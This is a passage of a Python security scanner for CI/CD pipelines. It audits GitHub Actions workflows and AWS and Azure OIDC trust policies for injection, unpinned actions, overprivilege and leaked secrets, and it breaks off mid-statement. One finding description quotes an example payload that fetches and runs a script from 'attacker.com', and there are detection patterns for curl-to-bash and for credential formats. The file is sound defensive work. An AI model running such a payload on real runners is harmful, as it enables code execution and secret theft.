"""
Supply Chain & CI/CD Pipeline Threat Defense Engine.

Engineered for multi-cloud and DevOps environments (GitHub Actions, GitLab CI,
Azure DevOps Pipelines, AWS CodePipeline). Implements static workflow security
vulnerability analysis (injection, unpinned actions, overprivilege), cloud OIDC
workload identity trust policy auditing, dependency manifest/SBOM supply chain
risk assessment, runtime pipeline audit log threat detection, and automated
guardrail policy synthesis (SLSA v1.0, OPA Rego, hardened workflows).
"""

from dataclasses import dataclass, field
from datetime import datetime, timezone
from enum import Enum
import hashlib
import json
import re
from typing import Any, Dict, List, Optional, Set, Tuple


class ThreatSeverity(str, Enum):
    """Threat severity levels aligned with Microsoft Sentinel and CVSS v3.1."""
    LOW = "LOW"
    MEDIUM = "MEDIUM"
    HIGH = "HIGH"
    CRITICAL = "CRITICAL"


class WorkflowVulnerabilityType(str, Enum):
    """Categorization of CI/CD workflow vulnerabilities and attack vectors."""
    PULL_REQUEST_TARGET_ABUSE = "PULL_REQUEST_TARGET_ABUSE"
    CONTEXT_SCRIPT_INJECTION = "CONTEXT_SCRIPT_INJECTION"
    UNPINNED_ACTION_REF = "UNPINNED_ACTION_REF"
    OVERPRIVILEGED_PERMISSIONS = "OVERPRIVILEGED_PERMISSIONS"
    PLAINTEXT_SECRET_LEAKAGE = "PLAINTEXT_SECRET_LEAKAGE"
    UNVERIFIED_BINARY_DOWNLOAD = "UNVERIFIED_BINARY_DOWNLOAD"
    SELF_HOSTED_RUNNER_EXPOSURE = "SELF_HOSTED_RUNNER_EXPOSURE"
    MISSING_JOB_TIMEOUT = "MISSING_JOB_TIMEOUT"


class OIDCVulnerabilityType(str, Enum):
    """Categorization of cloud OIDC workload identity trust misconfigurations."""
    WILDCARD_SUBJECT_CLAIM = "WILDCARD_SUBJECT_CLAIM"
    UNPROTECTED_BRANCH_FEDERATION = "UNPROTECTED_BRANCH_FEDERATION"
    AUDIENCE_MISCONFIGURATION = "AUDIENCE_MISCONFIGURATION"
    UNBOUND_ISSUER = "UNBOUND_ISSUER"


class DependencyThreatType(str, Enum):
    """Categorization of software supply chain and dependency vulnerabilities."""
    DEPENDENCY_CONFUSION_RISK = "DEPENDENCY_CONFUSION_RISK"
    KNOWN_MALICIOUS_PACKAGE = "KNOWN_MALICIOUS_PACKAGE"
    UNPINNED_VERSION = "UNPINNED_VERSION"
    INSECURE_REGISTRY_PROTOCOL = "INSECURE_REGISTRY_PROTOCOL"


class PipelineAnomalyType(str, Enum):
    """Categorization of runtime pipeline and audit log threat anomalies."""
    UNAUTHORIZED_RUNNER_REGISTRATION = "UNAUTHORIZED_RUNNER_REGISTRATION"
    SECRET_EXFILTRATION_BEACON = "SECRET_EXFILTRATION_BEACON"
    PROTECTED_BRANCH_BYPASS = "PROTECTED_BRANCH_BYPASS"
    ENVIRONMENT_SECRET_TAMPERING = "ENVIRONMENT_SECRET_TAMPERING"


class SLSALevel(str, Enum):
    """Supply chain Levels for Software Artifacts (SLSA v1.0) compliance tiers."""
    LEVEL_0 = "Build L0 (Non-compliant)"
    LEVEL_1 = "Build L1 (Basic automation & provenance)"
    LEVEL_2 = "Build L2 (Hosted build service, signed provenance)"
    LEVEL_3 = "Build L3 (Hardened isolated runner, cryptographic provenance)"


@dataclass
class SecurityFinding:
    """Represents a discrete security finding or threat anomaly."""
    finding_id: str
    title: str
    category: str
    severity: ThreatSeverity
    description: str
    mitre_attack_id: str
    resource: str
    remediation_guidance: str
    timestamp: str = field(default_factory=lambda: datetime.now(timezone.utc).isoformat())
    metadata: Dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "finding_id": self.finding_id,
            "title": self.title,
            "category": self.category,
            "severity": self.severity.value,
            "description": self.description,
            "mitre_attack_id": self.mitre_attack_id,
            "resource": self.resource,
            "remediation_guidance": self.remediation_guidance,
            "timestamp": self.timestamp,
            "metadata": self.metadata,
        }


@dataclass
class WorkflowAuditResult:
    """Security audit outcome for a CI/CD workflow specification."""
    workflow_path: str
    risk_score: float  # 0.0 (Clean) to 100.0 (Compromised)
    risk_level: str    # LOW, MEDIUM, HIGH, CRITICAL
    findings: List[SecurityFinding] = field(default_factory=list)
    passed_checks: List[str] = field(default_factory=list)
    slsa_level: SLSALevel = SLSALevel.LEVEL_1
    metadata: Dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "workflow_path": self.workflow_path,
            "risk_score": round(self.risk_score, 2),
            "risk_level": self.risk_level,
            "findings_count": len(self.findings),
            "findings": [f.to_dict() for f in self.findings],
            "passed_checks": self.passed_checks,
            "slsa_level": self.slsa_level.value,
            "metadata": self.metadata,
        }


@dataclass
class OIDCAuditResult:
    """Security audit outcome for Cloud OIDC Federated Identity trust policy."""
    provider_name: str
    role_arn_or_sp_id: str
    risk_score: float
    findings: List[SecurityFinding] = field(default_factory=list)
    is_secure: bool = True
    recommended_policy: Dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "provider_name": self.provider_name,
            "role_arn_or_sp_id": self.role_arn_or_sp_id,
            "risk_score": round(self.risk_score, 2),
            "is_secure": self.is_secure,
            "findings": [f.to_dict() for f in self.findings],
            "recommended_policy": self.recommended_policy,
        }


@dataclass
class DependencyAuditResult:
    """Security audit outcome for software package manifests or lockfiles."""
    manifest_name: str
    package_count: int
    vulnerable_packages: List[str] = field(default_factory=list)
    findings: List[SecurityFinding] = field(default_factory=list)
    risk_score: float = 0.0

    def to_dict(self) -> Dict[str, Any]:
        return {
            "manifest_name": self.manifest_name,
            "package_count": self.package_count,
            "vulnerable_packages": self.vulnerable_packages,
            "findings": [f.to_dict() for f in self.findings],
            "risk_score": round(self.risk_score, 2),
        }


@dataclass
class PipelineAuditReport:
    """Executive consolidated security posture assessment."""
    report_id: str
    summary: Dict[str, int]
    findings_by_severity: Dict[str, int]
    slsa_rating: str
    ssdf_alignment_score: float
    recommendations: List[str]
    generated_at: str = field(default_factory=lambda: datetime.now(timezone.utc).isoformat())

    def to_dict(self) -> Dict[str, Any]:
        return {
            "report_id": self.report_id,
            "summary": self.summary,
            "findings_by_severity": self.findings_by_severity,
            "slsa_rating": self.slsa_rating,
            "ssdf_alignment_score": round(self.ssdf_alignment_score, 2),
            "recommendations": self.recommendations,
            "generated_at": self.generated_at,
        }


class WorkflowSecurityAnalyzer:
    """
    Static analyzer for CI/CD pipeline definitions (GitHub Actions YAML).
    Detects code execution primitives, context expression injection,
    unpinned actions, overprivileged tokens, and missing security controls.
    """

    # Untrusted GitHub context variables that lead to command injection in inline run steps
    UNTRUSTED_CONTEXTS = [
        r"\$\{\{\s*github\.event\.issue\.title\s*\}\}",
        r"\$\{\{\s*github\.event\.issue\.body\s*\}\}",
        r"\$\{\{\s*github\.event\.pull_request\.title\s*\}\}",
        r"\$\{\{\s*github\.event\.pull_request\.body\s*\}\}",
        r"\$\{\{\s*github\.event\.comment\.body\s*\}\}",
        r"\$\{\{\s*github\.event\.review\.body\s*\}\}",
        r"\$\{\{\s*github\.event\.head_commit\.message\s*\}\}",
        r"\$\{\{\s*github\.head_ref\s*\}\}",
    ]

    # Secret patterns regex
    SECRET_PATTERNS = [
        (r"ghp_[A-Za-z0-9]{36}", "GitHub Personal Access Token (Classic)"),
        (r"github_pat_[A-Za-z0-9_]{82}", "GitHub Fine-Grained Personal Access Token"),
        (r"AKIA[0-9A-Z]{16}", "AWS Access Key ID"),
        (r"-----BEGIN (RSA|OPENSSH|EC|PRIVATE) KEY-----", "Cryptographic Private Key"),
        (r"(?i)api[_-]?key\s*[:=]\s*['\"][A-Za-z0-9_\-]{20,}['\"]", "Hardcoded API Key"),
    ]

    def analyze_workflow_yaml(
        self, yaml_content: str, workflow_name: str = "workflow.yml"
    ) -> WorkflowAuditResult:
        """
        Scans a workflow YAML string for critical supply chain flaws.
        """
        findings: List[SecurityFinding] = []
        passed_checks: List[str] = []

        # 1. Check pull_request_target abuse with head branch checkout
        pr_target_finding = self._check_pull_request_target_abuse(yaml_content, workflow_name)
        if pr_target_finding:
            findings.append(pr_target_finding)
        else:
            passed_checks.append("pull_request_target_isolation")

        # 2. Check context script injection in run steps
        injection_findings = self._check_context_script_injection(yaml_content, workflow_name)
        if injection_findings:
            findings.extend(injection_findings)
        else:
            passed_checks.append("run_context_injection_defense")

        # 3. Check for unpinned action references
        unpinned_findings = self._check_unpinned_actions(yaml_content, workflow_name)
        if unpinned_findings:
            findings.extend(unpinned_findings)
        else:
            passed_checks.append("action_commit_sha_pinning")

        # 4. Check for overprivileged permissions
        perm_finding = self._check_permissions_block(yaml_content, workflow_name)
        if perm_finding:
            findings.append(perm_finding)
        else:
            passed_checks.append("least_privilege_permissions_block")

        # 5. Check for plaintext secrets
        secret_findings = self._check_plaintext_secrets(yaml_content, workflow_name)
        if secret_findings:
            findings.extend(secret_findings)
        else:
            passed_checks.append("zero_plaintext_secrets_in_workflow")

        # 6. Check for unverified curl | bash commands
        download_findings = self._check_unverified_downloads(yaml_content, workflow_name)
        if download_findings:
            findings.extend(download_findings)
        else:
            passed_checks.append("secure_binary_ingestion_verification")

        # 7. Check for self-hosted runner exposure on untrusted events
        runner_finding = self._check_self_hosted_runners(yaml_content, workflow_name)
        if runner_finding:
            findings.append(runner_finding)
        else:
            passed_checks.append("runner_environment_isolation")

        # 8. Check for job timeouts
        timeout_finding = self._check_job_timeouts(yaml_content, workflow_name)
        if timeout_finding:
            findings.append(timeout_finding)
        else:
            passed_checks.append("job_execution_timeout_guards")

        # Calculate Risk Score (0-100)
        risk_score = 0.0
        severity_weights = {
            ThreatSeverity.CRITICAL: 35.0,
            ThreatSeverity.HIGH: 20.0,
            ThreatSeverity.MEDIUM: 10.0,
            ThreatSeverity.LOW: 5.0,
        }
        for f in findings:
            risk_score += severity_weights.get(f.severity, 5.0)
        risk_score = min(100.0, risk_score)

        if risk_score >= 60.0:
            risk_level = "CRITICAL"
            slsa_level = SLSALevel.LEVEL_0
        elif risk_score >= 40.0:
            risk_level = "HIGH"
            slsa_level = SLSALevel.LEVEL_1
        elif risk_score >= 20.0:
            risk_level = "MEDIUM"
            slsa_level = SLSALevel.LEVEL_2
        else:
            risk_level = "LOW"
            slsa_level = SLSALevel.LEVEL_3

        return WorkflowAuditResult(
            workflow_path=workflow_name,
            risk_score=risk_score,
            risk_level=risk_level,
            findings=findings,
            passed_checks=passed_checks,
            slsa_level=slsa_level,
            metadata={"lines_scanned": len(yaml_content.splitlines())},
        )

    def _check_pull_request_target_abuse(
        self, content: str, workflow_name: str
    ) -> Optional[SecurityFinding]:
        has_pr_target = re.search(r"on:\s*(?:\[[^\]]*pull_request_target[^\]]*\]|.*\bpull_request_target\b)", content)
        if not has_pr_target:
            return None

        # Check if checkout uses untrusted ref (head.sha, head.ref)
        head_checkout = re.search(
            r"actions/checkout@.*?(?:ref:\s*['\"]?\$\{\{\s*github\.event\.pull_request\.head\.(?:sha|ref)\s*\}\}|ref:\s*['\"]?\$\{\{\s*github\.head_ref\s*\}\})",
            content,
            re.DOTALL,
        )
        if head_checkout or "pull_request.head.sha" in content:
            return SecurityFinding(
                finding_id=f"FIND-SC-PRT-{hashlib.sha256(workflow_name.encode()).hexdigest()[:8]}",
                title="Critical pull_request_target Abuse with Untrusted Code Checkout",
                category=WorkflowVulnerabilityType.PULL_REQUEST_TARGET_ABUSE.value,
                severity=ThreatSeverity.CRITICAL,
                description=(
                    "The workflow triggers on 'pull_request_target' (which runs in the context of the "
                    "target base branch with access to repository secrets) and checks out untrusted code "
                    "from the attacker's head fork. This allows external pull requests to execute arbitrary "
                    "code with write permissions and exfiltrate GitHub secrets."
                ),
                mitre_attack_id="T1195.002",
                resource=workflow_name,
                remediation_guidance=(
                    "Switch trigger to 'pull_request' which runs with read-only permissions and no access "
                    "to secrets. If 'pull_request_target' is mandatory for automated labeling, do not checkout "
                    "untrusted fork code or execute build steps in the same job."
                ),
                metadata={"trigger": "pull_request_target", "checkout_target": "pull_request.head"},
            )
        return None

    def _check_context_script_injection(
        self, content: str, workflow_name: str
    ) -> List[SecurityFinding]:
        findings: List[SecurityFinding] = []
        lines = content.splitlines()
        in_run_block = False
        current_run_command: List[str] = []
        start_line = 0

        for idx, line in enumerate(lines, 1):
            stripped = line.strip()
            if re.match(r"^-\s*run:\s*\|?", stripped) or re.match(r"^run:\s*\|?", stripped):
                in_run_block = True
                start_line = idx
                current_run_command = [stripped]
                continue

            if in_run_block:
                # Check if still in run block indentation
                if stripped.startswith("- ") or (not line.startswith(" ") and stripped != ""):
                    # Run block ended; analyze collected block
                    block_text = "\n".join(current_run_command)
                    for pattern in self.UNTRUSTED_CONTEXTS:
                        match = re.search(pattern, block_text)
                        if match:
                            expr = match.group(0)
                            findings.append(
                                SecurityFinding(
                                    finding_id=f"FIND-SC-INJ-{hashlib.sha256(f'{workflow_name}:{start_line}:{expr}'.encode()).hexdigest()[:8]}",
                                    title=f"Context Expression Script Injection: {expr}",
                                    category=WorkflowVulnerabilityType.CONTEXT_SCRIPT_INJECTION.value,
                                    severity=ThreatSeverity.CRITICAL,
                                    description=(
                                        f"Untrusted context expression '{expr}' is interpolated directly into an "
                                        f"inline shell script at line {start_line}. An attacker can craft malicious input "
                                        "(e.g. `$(curl attacker.com/mal.sh | bash)`) to execute arbitrary commands on the runner."
                                    ),
                                    mitre_attack_id="T1059.004",
                                    resource=f"{workflow_name}:{start_line}",
                                    remediation_guidance=(
                                        "Pass untrusted context values through intermediate environment variables rather than "
                                        "direct string interpolation. E.g. `env: PR_TITLE: ${{ github.event.pull_request.title }}` "
                                        "and reference `$PR_TITLE` safely inside the script."
                                    ),
                                    metadata={"expression": expr, "line": start_line},
                                )
                            )
                    in_run_block = False
                    current_run_command = []
                else:
                    current_run_command.append(stripped)

        # Check trailing run block
        if in_run_block and current_run_command:
            block_text = "\n".join(current_run_command)
            for pattern in self.UNTRUSTED_CONTEXTS:
                match = re.search(pattern, block_text)
                if match:
                    expr = match.group(0)
                    findings.append(
                        SecurityFinding(
                            finding_id=f"FIND-SC-INJ-{hashlib.sha256(f'{workflow_name}:{start_line}:{expr}'.encode()).hexdigest()[:8]}",
                            title=f"Context Expression Script Injection: {expr}",
                            category=WorkflowVulnerabilityType.CONTEXT_SCRIPT_INJECTION.value,
                            severity=ThreatSeverity.CRITICAL,
                            description=(
                                f"Untrusted context expression '{expr}' is interpolated directly into inline shell script."
                            ),
                            mitre_attack_id="T1059.004",
                            resource=f"{workflow_name}:{start_line}",
                            remediation_guidance="Map untrusted context to an environment variable.",
                            metadata={"expression": expr, "line": start_line},
                        )
                    )

        return findings

    def _check_unpinned_actions(
        self, content: str, workflow_name: str
    ) -> List[SecurityFinding]:
        findings: List[SecurityFinding] = []
        # Matches uses: owner/action@tag where tag is NOT a 40-hex character SHA
        action_matches = re.finditer(r"uses:\s*([a-zA-Z0-9_\-\./]+)@([^\s#\n]+)", content)

        for match in action_matches:
            action_name = match.group(1).strip()
            action_ref = match.group(2).strip()

            # Skip local actions (./.github/actions/...) or docker:// actions
            if action_name.startswith(".") or action_name.startswith("docker://"):
                continue

            # Verify if ref is a 40-character hexadecimal commit hash
            if not re.match(r"^[0-9a-fA-F]{40}$", action_ref):
                findings.append(
                    SecurityFinding(
                        finding_id=f"FIND-SC-PIN-{hashlib.sha256(f'{workflow_name}:{action_name}:{action_ref}'.encode()).hexdigest()[:8]}",
                        title=f"Unpinned Third-Party Action Reference: {action_name}@{action_ref}",
                        category=WorkflowVulnerabilityType.UNPINNED_ACTION_REF.value,
                        severity=ThreatSeverity.MEDIUM,
                        description=(
                            f"Action '{action_name}' is pinned to mutable tag/branch '{action_ref}' rather than a full "
                            "40-character commit SHA hash. A compromise of the upstream repository or malicious tag update "
                            "allows supply chain attackers to inject malicious payload into your CI build runner."
                        ),
                        mitre_attack_id="T1195.001",
                        resource=f"{workflow_name} ({action_name}@{action_ref})",
                        remediation_guidance=(
                            f"Pin the action to an immutable full commit SHA (e.g. '{action_name}@<40_char_sha> # {action_ref}') "
                            "and enable Dependabot for automated version monitoring."
                        ),
                        metadata={"action": action_name, "ref": action_ref},
                    )
                )

        return findings

    def _check_permissions_block(
        self, content: str, workflow_name: str
    ) -> Optional[SecurityFinding]:
        # Check if permissions: write-all is used
        if re.search(r"permissions:\s*write-all", content):
            return SecurityFinding(
                finding_id=f"FIND-SC-PERM-{hashlib.sha256(workflow_name.encode()).hexdigest()[:8]}",
                title="Overprivileged GITHUB_TOKEN Permissions: write-all",
                category=WorkflowVulnerabilityType.OVERPRIVILEGED_PERMISSIONS.value,
                severity=ThreatSeverity.HIGH,
                description=(
                    "The workflow explicitly requests 'permissions: write-all', granting elevated write access "
                    "across all GitHub API scopes (contents, packages, deployments, id-token, issues, PRs). "
                    "Any vulnerability or untrusted code in the build can abuse this token to modify repository assets."
                ),
                mitre_attack_id="T1078.004",
                resource=workflow_name,
                remediation_guidance=(
                    "Define granular least-privilege permissions at the top-level or job level, such as "
                    "`permissions: { contents: read }` and explicitly grant only necessary writes."
                ),
                metadata={"requested_permissions": "write-all"},
            )

        # Check if permissions block is completely missing
        if not re.search(r"^permissions:", content, re.MULTILINE):
            return SecurityFinding(
                finding_id=f"FIND-SC-PERM-MISSING-{hashlib.sha256(workflow_name.encode()).hexdigest()[:8]}",
                title="Missing Explicit Top-Level Permissions Block (Defaults to Repository Setting)",
                category=WorkflowVulnerabilityType.OVERPRIVILEGED_PERMISSIONS.value,
                severity=ThreatSeverity.MEDIUM,
                description=(
                    "The workflow does not declare an explicit 'permissions' block, falling back to the organization "
                    "or repository default token permissions, which in many legacy settings defaults to read/write."
                ),
                mitre_attack_id="T1078.004",
                resource=workflow_name,
                remediation_guidance="Add `permissions: contents: read` at the top level of the workflow.",
                metadata={"missing_block": "permissions"},
            )

        return None

    def _check_plaintext_secrets(
        self, content: str, workflow_name: str
    ) -> List[SecurityFinding]:
        findings: List[SecurityFinding] = []
        for pattern, secret_type in self.SECRET_PATTERNS:
            matches = re.finditer(pattern, content)
            for m in matches:
                matched_val = m.group(0)
                # Mask secret value
                masked = matched_val[:4] + "*" * (len(matched_val) - 8) + matched_val[-4:] if len(matched_val) > 10 else "***"
                findings.append(
                    SecurityFinding(
                        finding_id=f"FIND-SC-SEC-{hashlib.sha256(f'{workflow_name}:{secret_type}'.encode()).hexdigest()[:8]}",
                        title=f"Hardcoded Plaintext Secret Detected: {secret_type}",
                        category=WorkflowVulnerabilityType.PLAINTEXT_SECRET_LEAKAGE.value,
                        severity=ThreatSeverity.CRITICAL,
                        description=(
                            f"Identified high-entropy pattern matching a {secret_type} ({masked}) hardcoded "
                            f"in workflow '{workflow_name}'. Storing secrets in plain text allows exposure to all repository viewers."
                        ),
                        mitre_attack_id="T1552.001",
                        resource=workflow_name,
                        remediation_guidance=(
                            "Revoke the compromised credential immediately. Migrate the secret to GitHub Encrypted "
                            "Secrets or an external secret vault (Azure Key Vault, AWS Secrets Manager) and inject via secrets context."
                        ),
                        metadata={"secret_type": secret_type, "masked_value": masked},
                    )
                )
        return findings

    def _check_unverified_downloads(
        self, content: str, workflow_name: str
    ) -> List[SecurityFinding]:
        findings: List[SecurityFinding] = []
        # Detect curl ... | bash or wget ... | sh patterns
        curl_bash_pattern = re.compile(r"(curl\s+[^|\n]+|wget\s+[^|\n]+)\s*\|\s*(bash|sh|zsh)", re.IGNORECASE)
        for idx, line in enumerate(content.splitlines(), 1):
            match = curl_bash_pattern.search(line)
            if match:
                findings.append(
                    SecurityFinding(
                        finding_id=f"FIND-SC-DL-{hashlib.sha256(f'{workflow_name}:{idx}'.encode()).hexdigest()[:8]}",
                        title="Unverified Remote Script Execution (curl | bash)",
                        category=WorkflowVulnerabilityType.UNVERIFIED_BINARY_DOWNLOAD.value,
                        severity=ThreatSeverity.HIGH,
                        description=(
                            f"Direct execution of unverified remote script (`{line.strip()}`) at line {idx}. "
                            "Adversaries executing DNS hijacking, CDN compromise, or man-in-the-middle attacks can tamper "
                            "with the downloaded payload to achieve full remote code execution on the runner."
                        ),
                        mitre_attack_id="T1105",
                        resource=f"{workflow_name}:{idx}",
                        remediation_guidance=(
                            "Download artifacts to a temporary directory, compute and verify the SHA-256 checksum against "
                            "an immutable known-good hash before executing."
                        ),
                        metadata={"command": line.strip(), "line": idx},
                    )
                )
        return findings

    def _check_self_hosted_runners(
        self, content: str, workflow_name: str
    ) -> Optional[SecurityFinding]:
        # Check if runs-on is self-hosted AND triggered on pull_request or issue
        runs_self_hosted = re.search(r"runs-on:\s*(?:\[[^\]]*self-hosted[^\]]*\]|self-hosted)", content)
        is_public_trigger = re.search(r"on:\s*(?:\[[^\]]*(?:pull_request|issue_comment)[^\]]*\]|.*\b(pull_request|issue_comment)\b)", content)

        if runs_self_hosted and is_public_trigger:
            return SecurityFinding(
                finding_id=f"FIND-SC-RUNNER-{hashlib.sha256(workflow_name.encode()).hexdigest()[:8]}",
                title="Self-Hosted Runner Exposed to Untrusted Pull Request Trigger",
                category=WorkflowVulnerabilityType.SELF_HOSTED_RUNNER_EXPOSURE.value,
                severity=ThreatSeverity.CRITICAL,
                description=(
                    "Workflow executes on a self-hosted runner and triggers on public 'pull_request' or 'issue_comment'. "
                    "External contributors can submit PRs that execute arbitrary malware directly on your corporate internal infrastructure, "
                    "pivot across internal networks, and capture runner credentials."
                ),
                mitre_attack_id="T1195.002",
                resource=workflow_name,
                remediation_guidance=(
                    "Migrate public workflows to GitHub-hosted ephemeral runners. If self-hosted runners are mandatory, "
                    "enforce ephemeral auto-scaling runners with strict network micro-segmentation and require repository collaborator approval."
                ),
                metadata={"runs_on": "self-hosted", "trigger": "public_pull_request"},
            )
        return None

    def _check_job_timeouts(
        self, content: str, workflow_name: str
    ) -> Optional[SecurityFinding]:
        # Check if timeout-minutes is present
        if not re.search(r"timeout-minutes:\s*\d+", content):
            return SecurityFinding(
                finding_id=f"FIND-SC-TIMEOUT-{hashlib.sha256(workflow_name.encode()).hexdigest()[:8]}",
                title="Missing Job Execution Timeout Guard",
                category=WorkflowVulnerabilityType.MISSING_JOB_TIMEOUT.value,
                severity=ThreatSeverity.LOW,
                description=(
                    "The workflow does not specify 'timeout-minutes'. If a job hangs or is hijacked for cryptomining, "
                    "it will run up to the default maximum 6-hour limit, burning compute minutes and delaying pipeline queue."
                ),
                mitre_attack_id="T1496",
                resource=workflow_name,
                remediation_guidance="Configure an explicit `timeout-minutes: 15` or appropriate threshold for each job.",
                metadata={"default_timeout": "6 hours"},
            )
        return None


class OIDCFederationAuditor:
    """
    Auditor for Cloud OIDC Workload Identity Federation trust policies.
    Assesses AWS IAM Role Trust Policies (AssumeRoleWithWebIdentity) and
    Azure Entra ID Workload Identity Federated Credentials.
    """

    def audit_aws_trust_policy(
        self, policy_doc: Dict[str, Any], role_arn: str
    ) -> OIDCAuditResult:
        """
        Audits an AWS IAM assume role trust policy configured for GitHub OIDC.
        """
        findings: List[SecurityFinding] = []
        statements = policy_doc.get("Statement", [])
        if isinstance(statements, dict):
            statements = [statements]

        github_oidc_issuer = "token.actions.githubusercontent.com"

        for stmt in statements:
            effect = stmt.get("Effect", "")
            action = stmt.get("Action", "")
            if effect != "Allow":
                continue

            # Check if Action matches sts:AssumeRoleWithWebIdentity
            actions = [action] if isinstance(action, str) else action
            if not any(a in ("sts:AssumeRoleWithWebIdentity", "*") for a in actions):
                continue

            # Check Principal
            principal = stmt.get("Principal", {})
            federated = principal.get("Federated", "")
            if github_oidc_issuer not in federated and ":oidc-provider/token.actions.githubusercontent.com" not in federated:
                continue

            # Evaluate Conditions
            condition = stmt.get("Condition", {})
            string_like = condition.get("StringLike", {})
            string_equals = condition.get("StringEquals", {})

            # 1. Check sub claim restrictions
            sub_val = (
                string_equals.get(f"{github_oidc_issuer}:sub")
                or string_like.get(f"{github_oidc_issuer}:sub")
            )

            if not sub_val:
                findings.append(
                    SecurityFinding(
                        finding_id=f"FIND-OIDC-NOSUB-{hashlib.sha256(role_arn.encode()).hexdigest()[:8]}",
                        title="OIDC Trust Policy Missing Subject (sub) Claim Restriction",
                        category=OIDCVulnerabilityType.WILDCARD_SUBJECT_CLAIM.value,
                        severity=ThreatSeverity.CRITICAL,
                        description=(
                            f"Role '{role_arn}' trusts GitHub Actions OIDC without verifying the 'sub' (subject) claim. "
                            "ANY repository across the entirety of GitHub can mint a token and assume this cloud role!"
                        ),
                        mitre_attack_id="T1548.005",
                        resource=role_arn,
                        remediation_guidance="Enforce `token.actions.githubusercontent.com:sub: repo:<org>/<repo>:ref:refs/heads/main` in Condition.",
                        metadata={"role_arn": role_arn, "missing": "sub"},
                    )
                )
            else:
                sub_strings = [sub_val] if isinstance(sub_val, str) else sub_val
                for sub in sub_strings:
                    # Check for wildcard org or repo: repo:my-org/*:* or *
                    if sub == "*" or re.match(r"^repo:[^/]+/\*.*", sub) or sub.endswith(":*"):
                        findings.append(
                            SecurityFinding(
                                finding_id=f"FIND-OIDC-SUBWILD-{hashlib.sha256(f'{role_arn}:{sub}'.encode()).hexdigest()[:8]}",
                                title=f"Overly Broad OIDC Subject Wildcard Claim: {sub}",
                                category=OIDCVulnerabilityType.WILDCARD_SUBJECT_CLAIM.value,
                                severity=ThreatSeverity.HIGH,
                                description=(
                                    f"The subject claim condition '{sub}' uses broad wildcards allowing multiple "
                                    "unapproved repositories or arbitrary branches/pull requests to assume high-privilege credentials."
                                ),
                                mitre_attack_id="T1098.001",
                                resource=role_arn,
                                remediation_guidance="Pin subject claim strictly to specific repository and protected branch or deployment environment.",
                                metadata={"sub_claim": sub},
                            )
                        )

            # 2. Check audience (aud) claim
            aud_val = (
                string_equals.get(f"{github_oidc_issuer}:aud")
                or string_like.get(f"{github_oidc_issuer}:aud")
            )
            if not aud_val or aud_val != "sts.amazonaws.com":
                findings.append(
                    SecurityFinding(
                        finding_id=f"FIND-OIDC-AUD-{hashlib.sha256(role_arn.encode()).hexdigest()[:8]}",
                        title="OIDC Trust Policy Missing or Invalid Audience Claim",
                        category=OIDCVulnerabilityType.AUDIENCE_MISCONFIGURATION.value,
                        severity=ThreatSeverity.HIGH,
                        description=(
                            f"Role '{role_arn}' does not strictly validate the audience claim (`aud: sts.amazonaws.com`). "
                            "This exposes the identity provider to token replay and token substitution attacks."
                        ),
                        mitre_attack_id="T1556",
                        resource=role_arn,
                        remediation_guidance="Add `StringEquals: token.actions.githubusercontent.com:aud: sts.amazonaws.com`.",
                        metadata={"aud_claim": aud_val},
                    )
                )

        risk_score = min(100.0, sum(35.0 if f.severity == ThreatSeverity.CRITICAL else 20.0 for f in findings))
        is_secure = len(findings) == 0

        # Construct recommended least-privilege policy
        recommended_policy = {
            "Version": "2012-10-17",
            "Statement": [
                {
                    "Effect": "Allow",
                    "Principal": {
                        "Federated": "arn:aws:iam::<ACCOUNT_ID>:oidc-provider/token.actions.githubusercontent.com"
                    },
                    "Action": "sts:AssumeRoleWithWebIdentity",
                    "Condition": {
                        "StringEquals": {
                            "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
                            "token.actions.githubusercontent.com:sub": "repo:<ORG>/<REPO>:ref:refs/heads/main",
                        }
                    },
                }
            ],
        }

        return OIDCAuditResult(
            provider_name="AWS IAM OIDC Federation",
            role_arn_or_sp_id=role_arn,
            risk_score=risk_score,
            findings=findings,
            is_secure=is_secure,
            recommended_policy=recommended_policy,
        )

    def audit_azure_federated_credential(
        self, credential_doc: Dict[str, Any], sp_id: str
    ) -> OIDCAuditResult:
        """
        Audits an Azure Entra ID Workload Identity Federated Credential document.
        """
        findings: List[SecurityFinding] = []
        issuer = credential_doc.get("issuer", "")
        subject = credential_doc.get("subject", "")
        audiences = credential_doc.get("audiences", [])

        # Validate issuer
        if issuer != "https://token.actions.githubusercontent.com":
            findings.append(
                SecurityFinding(
                    finding_id=f"FIND-AZ-ISSUER-{hashlib.sha256(sp_id.encode()).hexdigest()[:8]}",
                    title="Unexpected Azure Federated Credential Issuer",
                    category=OIDCVulnerabilityType.UNBOUND_ISSUER.value,
                    severity=ThreatSeverity.MEDIUM,
                    description=f"Issuer '{issuer}' does not match standard GitHub Actions OIDC endpoint.",
                    mitre_attack_id="T1556",
                    resource=sp_id,
                    remediation_guidance="Ensure issuer is 'https://token.actions.githubusercontent.com'.",
                    metadata={"issuer": issuer},
                )
            )

        # Validate audience
        if "api://AzureADTokenExchange" not in audiences:
            findings.append(
                SecurityFinding(
                    finding_id=f"FIND-AZ-AUD-{hashlib.sha256(sp_id.encode()).hexdigest()[:8]}",
                    title="Azure Federated Credential Missing Standard Token Exchange Audience",
                    category=OIDCVulnerabilityType.AUDIENCE_MISCONFIGURATION.value,
                    severity=ThreatSeverity.HIGH,
                    description="Federated credential does not enforce 'api://AzureADTokenExchange' audience.",
                    mitre_attack_id="T1556",
                    resource=sp_id,
                    remediation_guidance="Configure audience to `api://AzureADTokenExchange`.",
                    metadata={"audiences": audiences},
                )
            )

        # Validate subject pattern
        # Allowed format: repo:<owner>/<repo>:ref:refs/heads/<branch> or repo:<owner>/<repo>:environment:<env>
        valid_subject_pattern = re.compile(
            r"^repo:[a-zA-Z0-9_\-\.]+/[a-zA-Z0-9_\-\.]+:(ref:refs/heads/[a-zA-Z0-9_\-\./]+|environment:[a-zA-Z0-9_\-\.]+|ref:refs/tags/[a-zA-Z0-9_\-\.]+)$"
        )
        if "*" in subject or not valid_subject_pattern.match(subject):
            findings.append(
                SecurityFinding(
                    finding_id=f"FIND-AZ-SUB-{hashlib.sha256(f'{sp_id}:{subject}'.encode()).hexdigest()[:8]}",
                    title=f"Insecure Azure Federated Credential Subject: {subject}",
                    category=OIDCVulnerabilityType.WILDCARD_SUBJECT_CLAIM.value,
                    severity=ThreatSeverity.HIGH,
                    description=(
